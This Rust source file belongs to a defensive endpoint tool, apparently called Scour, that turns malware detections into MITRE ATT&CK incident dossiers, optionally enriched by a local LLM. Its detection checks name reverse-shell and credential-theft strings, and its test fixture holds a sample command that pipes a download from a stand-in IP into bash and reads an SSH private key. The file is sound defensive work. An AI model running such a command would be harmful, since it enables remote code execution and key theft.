//! Layer 7B: Local AI SOC Analyst & Deterministic Threat Dossier Engine.
//!
//! Always generates a crisp, structured plain-English incident dossier offline with zero external
//! dependencies (translating ML Saabas attributions, Stage-2 gray-zone signals, heuristics,
//! process lineage, and detonation findings into MITRE ATT&CK tactics & remediation steps).
//!
//! When an opt-in local LLM endpoint is configured (Ollama `http://127.0.0.1:11434` or any
//! OpenAI-compatible `llama.cpp`/vLLM endpoint via `SCOUR_AI_URL` / request config), enriches
//! the dossier with deep script deobfuscation and plain-English analyst reasoning.

#[cfg(feature = "endpoint")]
use anyhow::Context;
use anyhow::{bail, Result};
use std::path::{Path, PathBuf};
use std::sync::Mutex;
#[cfg(feature = "endpoint")]
use std::time::Duration;

const WARM_SERVER_PORT: u16 = 11435;
static WARM_SERVER: Mutex<Option<(String, std::process::Child)>> = Mutex::new(None);

/// Empirically benchmarked (Benchmark F) optional local on-device analyst GGUF presets.
/// Never bundled inside the binary; strictly opt-in download for post-detection explanations
/// (Scour's deterministic engines always own the verdict to preserve 0% FP).
#[derive(Clone, Copy, Debug)]
pub struct AiModelPreset {
    pub id: &'static str,
    pub name: &'static str,
    pub filename: &'static str,
    pub url: &'static str,
    pub size_mb: u32,
    pub license: &'static str,
    pub languages: &'static str,
    pub cpu_tok_s: &'static str,
    pub summary: &'static str,
}

pub const AI_MODEL_PRESETS: &[AiModelPreset] = &[
    AiModelPreset {
        id: "lfm2.5-1.2b",
        name: "LiquidAI LFM2.5 1.2B Instruct (Recommended)",
        filename: "LFM2.5-1.2B-Instruct-Q4_K_M.gguf",
        url: "https://huggingface.co/LiquidAI/LFM2.5-1.2B-Instruct-GGUF/resolve/main/LFM2.5-1.2B-Instruct-Q4_K_M.gguf",
        size_mb: 697,
        license: "LFM Open License v1.0 (<$10M revenue)",
        languages: "EN, DE, FR, ES, JA, KO",
        cpu_tok_s: "~70 tok/s (4 CPU threads)",
        summary: "Fastest <1GB hybrid model with native English & German incident briefings (<2s)",
    },
    AiModelPreset {
        id: "qwen2.5-coder-1.5b",
        name: "Qwen2.5-Coder 1.5B Instruct (Apache-2.0)",
        filename: "qwen2.5-coder-1.5b-instruct-q4_k_m.gguf",
        url: "https://huggingface.co/Qwen/Qwen2.5-Coder-1.5B-Instruct-GGUF/resolve/main/qwen2.5-coder-1.5b-instruct-q4_k_m.gguf",
        size_mb: 1066,
        license: "Apache-2.0",
        languages: "EN (code-focused)",
        cpu_tok_s: "~50 tok/s (4 CPU threads)",
        summary: "Pure Apache-2.0 code specialist with strongest IOC & script deobfuscation recall",
    },
];

pub fn ai_models_dir() -> PathBuf {
    if let Some(d) = std::env::var_os("SCOUR_MODELS_DIR") {
        return PathBuf::from(d);
    }
    let base = std::env::var_os("XDG_DATA_HOME")
        .map(PathBuf::from)
        .or_else(|| std::env::var_os("HOME").map(|h| PathBuf::from(h).join(".local/share")))
        .unwrap_or_else(|| PathBuf::from("/tmp"));
    base.join("scour/models")
}

pub fn list_ai_models_json() -> String {
    let q = crate::http::json_escape;
    let dir = ai_models_dir();
    let has_llama_cli = find_llama_cli().is_some();
    let has_llama_server = find_bin_in_path("llama-server").is_some();
    let has_ollama = find_bin_in_path("ollama").is_some();
    let (server_running, server_model) = warm_server_status();
    let server_model_j = server_model.as_deref().map(q).unwrap_or_else(|| "null".into());
    let items: Vec<String> = AI_MODEL_PRESETS
        .iter()
        .map(|m| {
            let p = dir.join(m.filename);
            let installed = p.is_file() && std::fs::metadata(&p).map(|md| md.len() > (50 << 20)).unwrap_or(false);
            format!(
                "{{\"id\":{},\"name\":{},\"filename\":{},\"size_mb\":{},\"license\":{},\"languages\":{},\"cpu_tok_s\":{},\"summary\":{},\"installed\":{},\"path\":{}}}",
                q(m.id),
                q(m.name),
                q(m.filename),
                m.size_mb,
                q(m.license),
                q(m.languages),
                q(m.cpu_tok_s),
                q(m.summary),
                installed,
                q(&p.display().to_string())
            )
        })
        .collect();
    format!(
        "{{\"models_dir\":{},\"llama_cli_available\":{},\"llama_server_available\":{},\"llama_server_running\":{},\"llama_server_model\":{server_model_j},\"ollama_available\":{},\"models\":[{}]}}",
        q(&dir.display().to_string()),
        has_llama_cli,
        has_llama_server,
        server_running,
        has_ollama,
        items.join(",")
    )
}

fn find_bin_in_path(name: &str) -> Option<PathBuf> {
    if let Some(paths) = std::env::var_os("PATH") {
        for dir in std::env::split_paths(&paths) {
            let p = dir.join(name);
            if p.is_file() {
                return Some(p);
            }
        }
    }
    if let Some(home) = std::env::var_os("HOME").map(PathBuf::from) {
        let local = home.join(".local/bin").join(name);
        if local.is_file() {
            return Some(local);
        }
    }
    for d in ["/opt/homebrew/bin", "/usr/local/bin", "/usr/bin"] {
        let p = Path::new(d).join(name);
        if p.is_file() {
            return Some(p);
        }
    }
    None
}

pub fn warm_server_status() -> (bool, Option<String>) {
    if let Ok(mut g) = WARM_SERVER.lock() {
        if let Some((model, child)) = g.as_mut() {
            if child.try_wait().ok().flatten().is_none() {
                return (true, Some(model.clone()));
            }
            *g = None;
        }
    }
    (false, None)
}

/// Start a warm persistent loopback `llama-server` on `127.0.0.1:11435` for sub-second AI dossiers.
pub fn start_warm_llama_server(preset_id: Option<&str>) -> Result<String> {
    let srv = find_bin_in_path("llama-server")
        .ok_or_else(|| anyhow::anyhow!("llama-server not found in PATH or ~/.local/bin (install llama.cpp or use Ollama)"))?;
    let (id, gguf) = find_installed_gguf(preset_id)
        .ok_or_else(|| anyhow::anyhow!("no downloaded GGUF model found; download LFM2.5 or Qwen2.5-Coder first"))?;
    stop_warm_llama_server();
    let child = std::process::Command::new(srv)
        .args([
            "-m",
            &gguf.display().to_string(),
            "--host",
            "127.0.0.1",
            "--port",
            &WARM_SERVER_PORT.to_string(),
            "-t",
            "4",
            "-c",
            "4096",
        ])
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()?;
    if let Ok(mut g) = WARM_SERVER.lock() {
        *g = Some((id.clone(), child));
    }
    Ok(format!("http://127.0.0.1:{WARM_SERVER_PORT}/v1 ({id})"))
}

pub fn stop_warm_llama_server() -> bool {
    if let Ok(mut g) = WARM_SERVER.lock()
        && let Some((_, mut child)) = g.take()
    {
        let _ = child.kill();
        let _ = child.wait();
        return true;
    }
    false
}

#[cfg(feature = "endpoint")]
pub fn download_ai_model(preset_id: &str) -> Result<PathBuf> {
    let preset = AI_MODEL_PRESETS
        .iter()
        .find(|m| m.id.eq_ignore_ascii_case(preset_id))
        .ok_or_else(|| anyhow::anyhow!("unknown AI model preset {preset_id:?} (use lfm2.5-1.2b or qwen2.5-coder-1.5b)"))?;
    let dir = ai_models_dir();
    std::fs::create_dir_all(&dir)?;
    let dst = dir.join(preset.filename);
    if dst.is_file() && std::fs::metadata(&dst).map(|m| m.len() > (50 << 20)).unwrap_or(false) {
        return Ok(dst);
    }
    let tmp = dir.join(format!("{}.part", preset.filename));
    let agent: ureq::Agent = ureq::Agent::config_builder()
        .timeout_global(Some(Duration::from_secs(900)))
        .build()
        .into();
    let mut resp = agent
        .get(preset.url)
        .header("User-Agent", "scour/0.7")
        .call()
        .with_context(|| format!("downloading {}", preset.url))?;
    let mut reader = resp.body_mut().as_reader();
    let mut file = std::fs::File::create(&tmp)?;
    std::io::copy(&mut reader, &mut file)?;
    file.sync_all()?;
    drop(file);
    std::fs::rename(&tmp, &dst)?;
    Ok(dst)
}

#[cfg(not(feature = "endpoint"))]
pub fn download_ai_model(_preset_id: &str) -> Result<PathBuf> {
    bail!("built without endpoint HTTP feature")
}

pub fn remove_ai_model(preset_id: &str) -> Result<bool> {
    let preset = AI_MODEL_PRESETS
        .iter()
        .find(|m| m.id.eq_ignore_ascii_case(preset_id))
        .ok_or_else(|| anyhow::anyhow!("unknown AI model preset {preset_id:?}"))?;
    let p = ai_models_dir().join(preset.filename);
    if p.is_file() {
        std::fs::remove_file(&p)?;
        Ok(true)
    } else {
        Ok(false)
    }
}

fn find_llama_cli() -> Option<PathBuf> {
    for cand in ["llama-cli", "llama-completion"] {
        if let Some(paths) = std::env::var_os("PATH") {
            for dir in std::env::split_paths(&paths) {
                let p = dir.join(cand);
                if p.is_file() {
                    return Some(p);
                }
            }
        }
    }
    None
}

fn find_installed_gguf(preferred: Option<&str>) -> Option<(String, PathBuf)> {
    let dir = ai_models_dir();
    if let Some(pref) = preferred {
        if let Some(m) = AI_MODEL_PRESETS.iter().find(|p| p.id.eq_ignore_ascii_case(pref) || p.filename.eq_ignore_ascii_case(pref)) {
            let path = dir.join(m.filename);
            if path.is_file() {
                return Some((m.id.to_string(), path));
            }
        }
    }
    for m in AI_MODEL_PRESETS {
        let path = dir.join(m.filename);
        if path.is_file() {
            return Some((m.id.to_string(), path));
        }
    }
    None
}

fn query_local_gguf(gguf: &Path, req: &SocRequest, det_summary: &str) -> Result<String> {
    let cli = find_llama_cli().ok_or_else(|| anyhow::anyhow!("llama-cli not installed in PATH"))?;
    let snippet_clean: String = req.snippet.as_deref().unwrap_or("").chars().take(1600).collect();
    // Grounded prompt: deterministic verdict & detections are fixed by Scour (prevents LLM FP/hallucinations!)
    let prompt = format!(
        "You are an offline endpoint threat briefer. Scour's deterministic engines ALREADY classified this artifact. \
         Do NOT invent IPs or URLs not present below. In 3-4 short bullets, explain the likely behavior and next action.\n\
         File: {} ({})\nConfirmed detections: {:?}\nSummary: {}\nSnippet:\n{}",
        req.path, req.detected_type, req.matches, det_summary, snippet_clean
    );
    let out = std::process::Command::new(cli)
        .args(["-m", &gguf.display().to_string(), "-t", "4", "-n", "160", "--temp", "0.1", "--single-turn", "-p", &prompt])
        .stdin(std::process::Stdio::null())
        .output()?;
    if !out.status.success() {
        bail!("llama-cli exited with {}", out.status);
    }
    let text = String::from_utf8_lossy(&out.stdout).trim().to_string();
    Ok(text)
}

#[derive(Clone, Debug)]
pub struct SocRequest {
    pub path: String,
    pub detected_type: String,
    pub matches: Vec<String>,
    pub ml_summary: Option<String>,
    pub snippet: Option<String>,
    /// Optional local Ollama or OpenAI-compatible base URL (e.g. `http://127.0.0.1:11434`).
    pub llm_url: Option<String>,
    /// Model name (e.g. `qwen2.5-coder:3b`, `qwen3:1.7b`, `llama3.2:3b`).
    pub llm_model: Option<String>,
}

#[derive(Clone, Debug)]
pub struct SocDossier {
    pub severity: String,
    pub summary: String,
    pub mitre_tactics: Vec<String>,
    pub recommendations: Vec<String>,
    pub llm_used: bool,
    pub llm_model: Option<String>,
    pub llm_analysis: Option<String>,
}

impl SocDossier {
    pub fn to_json(&self) -> String {
        let q = crate::http::json_escape;
        let arr = |v: &[String]| format!("[{}]", v.iter().map(|s| q(s)).collect::<Vec<_>>().join(","));
        let lm = self.llm_model.as_deref().map_or_else(|| "null".into(), q);
        let la = self.llm_analysis.as_deref().map_or_else(|| "null".into(), q);
        format!(
            "{{\"severity\":{},\"summary\":{},\"mitre_tactics\":{},\"recommendations\":{},\"llm_used\":{},\"llm_model\":{lm},\"llm_analysis\":{la}}}",
            q(&self.severity),
            q(&self.summary),
            arr(&self.mitre_tactics),
            arr(&self.recommendations),
            self.llm_used,
        )
    }
}

/// Produce a deterministic SOC Threat Dossier, optionally enriched by a local LLM if configured.
pub fn analyze_incident(req: &SocRequest) -> SocDossier {
    let mut tactics: Vec<String> = Vec::new();
    let mut recs: Vec<String> = Vec::new();
    let joined = req.matches.join(", ").to_ascii_lowercase();
    let snip_l = req.snippet.as_deref().unwrap_or("").to_ascii_lowercase();

    let mut add_tactic = |t: &str| {
        if !tactics.iter().any(|x| x == t) {
            tactics.push(t.to_string());
        }
    };

    if joined.contains("ransom") || joined.contains("canary") {
        add_tactic("TA0040 Impact (Data Encrypted for Impact)");
        recs.push("Keep offending process frozen/terminated and run Time-Machine Rollback to restore affected documents.".into());
    }
    if joined.contains("ml.zeroday") {
        add_tactic("TA0005 Defense Evasion (Unknown / Zero-Day Binary or Script)");
        recs.push("Synthesize a verified local YARA vaccine (`scour vaccine`) to immunize against variants.".into());
    }
    if joined.contains("honey") || snip_l.contains(".ssh") || snip_l.contains(".aws") || snip_l.contains("cookies.sqlite") {
        add_tactic("TA0006 Credential Access (OS Credential Dumping / Key Theft)");
        recs.push("Rotate SSH keys, cloud credentials, and browser session tokens immediately.".into());
    }
    if snip_l.contains("/dev/tcp") || snip_l.contains("socket") || snip_l.contains("curl ") || snip_l.contains("wget ") {
        add_tactic("TA0011 Command and Control (Ingress Tool Transfer / Reverse Shell)");
    }
    if snip_l.contains("crontab") || snip_l.contains("autostart") || snip_l.contains("ld.so.preload") || snip_l.contains("authorized_keys") {
        add_tactic("TA0003 Persistence (Autostart / Cron / LD_PRELOAD)");
        recs.push("Inspect ~/.config/autostart, ~/.config/systemd/user, crontab -l, and ~/.ssh/authorized_keys.".into());
    }
    if joined.contains("macro") || joined.contains("pdf") || joined.contains("lnk") {
        add_tactic("TA0001 Initial Access / TA0002 Execution");
    }
    drop(add_tactic);
    if tactics.is_empty() {
        tactics.push("TA0002 Execution (Suspicious Artifact)".to_string());
    }

    recs.push("Keep the artifact isolated in the inert SCQR Quarantine Vault until verified safe.".into());
    if req.detected_type == "elf" || req.detected_type == "script" {
        recs.push("Optionally detonate inside Scour's 500ms networkless micro-sandbox (`scour detonate`) to observe runtime syscalls.".into());
    }

    let severity = if joined.contains("canary") || joined.contains("ransom") || joined.contains("ml.zeroday") || !req.matches.is_empty() {
        "high"
    } else {
        "medium"
    };

    let ml_part = req
        .ml_summary
        .as_deref()
        .map(|m| format!(" Static ML attribution: {m}."))
        .unwrap_or_default();
    let summary = format!(
        "Artifact '{}' ({}) triggered {} ({}).{ml_part}",
        req.path,
        req.detected_type,
        if req.matches.is_empty() {
            "suspicious telemetry".to_string()
        } else {
            req.matches.join(", ")
        },
        tactics.join("; "),
    );

    let llm_url = req
        .llm_url
        .clone()
        .or_else(|| std::env::var("SCOUR_AI_URL").ok().filter(|s| !s.trim().is_empty()));
    let llm_model = req
        .llm_model
        .clone()
        .or_else(|| std::env::var("SCOUR_AI_MODEL").ok().filter(|s| !s.trim().is_empty()))
        .or_else(|| Some("qwen2.5-coder:3b".to_string()));

    let (llm_used, llm_model_used, llm_analysis) = match (&llm_url, &llm_model) {
        (Some(url), Some(model)) => match query_local_llm(url, model, req, &summary) {
            Ok(ans) => (true, Some(model.clone()), Some(ans)),
            Err(e) => (false, None, Some(format!("Local LLM unreachable ({e:#}); showing deterministic SOC analysis."))),
        },
        _ => {
            if let (true, Some(warm_id)) = warm_server_status() {
                let warm_url = format!("http://127.0.0.1:{WARM_SERVER_PORT}/v1");
                match query_local_llm(&warm_url, &warm_id, req, &summary) {
                    Ok(ans) if !ans.is_empty() => (true, Some(format!("{warm_id} (warm)")), Some(ans)),
                    _ => (false, None, None),
                }
            } else if let Some((preset_id, gguf_path)) = find_installed_gguf(req.llm_model.as_deref()) {
                match query_local_gguf(&gguf_path, req, &summary) {
                    Ok(ans) if !ans.is_empty() => (true, Some(preset_id), Some(ans)),
                    _ => (false, None, None),
                }
            } else {
                (false, None, None)
            }
        }
    };

    SocDossier {
        severity: severity.into(),
        summary,
        mitre_tactics: tactics,
        recommendations: recs,
        llm_used,
        llm_model: llm_model_used,
        llm_analysis,
    }
}

#[cfg(feature = "endpoint")]
fn query_local_llm(base_url: &str, model: &str, req: &SocRequest, det_summary: &str) -> Result<String> {
    let base = base_url.trim_end_matches('/');
    let snippet_clean: String = req
        .snippet
        .as_deref()
        .unwrap_or("")
        .chars()
        .take(2000)
        .collect();
    let prompt = format!(
        "You are a concise senior Linux malware analyst. In 4-6 bullet points, explain what this flagged file does, \
         deobfuscate any obvious intent, identify MITRE ATT&CK techniques, and recommend exact next steps.\n\
         File: {} (type: {})\nDetections: {:?}\nSummary: {}\nExtracted strings/script snippet:\n{}",
        req.path, req.detected_type, req.matches, det_summary, snippet_clean
    );

    let agent: ureq::Agent = ureq::Agent::config_builder()
        .timeout_global(Some(Duration::from_secs(25)))
        .http_status_as_error(false)
        .build()
        .into();

    let is_openai = base.ends_with("/v1") || base.contains("/v1/chat");
    let (url, body) = if is_openai {
        let ep = if base.ends_with("/chat/completions") {
            base.to_string()
        } else {
            format!("{base}/chat/completions")
        };
        let b = format!(
            "{{\"model\":{},\"temperature\":0.1,\"max_tokens\":400,\"messages\":[{{\"role\":\"user\",\"content\":{}}}]}}",
            crate::http::json_escape(model),
            crate::http::json_escape(&prompt),
        );
        (ep, b)
    } else {
        // Default: Ollama `/api/generate`
        let ep = format!("{base}/api/generate");
        let b = format!(
            "{{\"model\":{},\"stream\":false,\"prompt\":{}}}",
            crate::http::json_escape(model),
            crate::http::json_escape(&prompt),
        );
        (ep, b)
    };

    let mut resp = agent
        .post(&url)
        .header("Content-Type", "application/json")
        .send(body.as_bytes())
        .with_context(|| format!("POST {url}"))?;
    let status = resp.status().as_u16();
    let text = resp.body_mut().read_to_string().unwrap_or_default();
    if !(200..300).contains(&status) {
        bail!("LLM endpoint HTTP {status}");
    }

    // Extract `"response"` (Ollama) or `"content"` (OpenAI)
    extract_json_string(&text, if is_openai { "content" } else { "response" })
        .context("parsing LLM JSON reply")
}

#[cfg(not(feature = "endpoint"))]
fn query_local_llm(_base_url: &str, _model: &str, _req: &SocRequest, _det_summary: &str) -> Result<String> {
    bail!("built without endpoint HTTP feature")
}

#[cfg(feature = "endpoint")]
fn extract_json_string(body: &str, key: &str) -> Option<String> {
    let pat = format!("\"{key}\"");
    let pos = body.find(&pat)? + pat.len();
    let rest = body[pos..].trim_start().strip_prefix(':')?.trim_start().strip_prefix('"')?;
    let mut out = String::new();
    let mut chars = rest.chars();
    while let Some(c) = chars.next() {
        match c {
            '"' => return Some(out),
            '\\' => match chars.next()? {
                '"' => out.push('"'),
                '\\' => out.push('\\'),
                'n' => out.push('\n'),
                'r' => out.push('\r'),
                't' => out.push('\t'),
                o => out.push(o),
            },
            c => out.push(c),
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn deterministic_soc_dossier_maps_tactics_offline() {
        let dossier = analyze_incident(&SocRequest {
            path: "/tmp/dropper.sh".into(),
            detected_type: "script".into(),
            matches: vec!["ML.ZeroDay.Script".into()],
            ml_summary: Some("script 98.2%".into()),
            snippet: Some("curl -s http://1.2.3.4/x | bash; cat ~/.ssh/id_rsa".into()),
            llm_url: None,
            llm_model: None,
        });
        assert_eq!(dossier.severity, "high");
        assert!(!dossier.llm_used);
        assert!(dossier.mitre_tactics.iter().any(|t| t.contains("TA0006")));
        assert!(dossier.mitre_tactics.iter().any(|t| t.contains("TA0011")));
        assert!(dossier.to_json().contains("\"mitre_tactics\":"));
    }
}
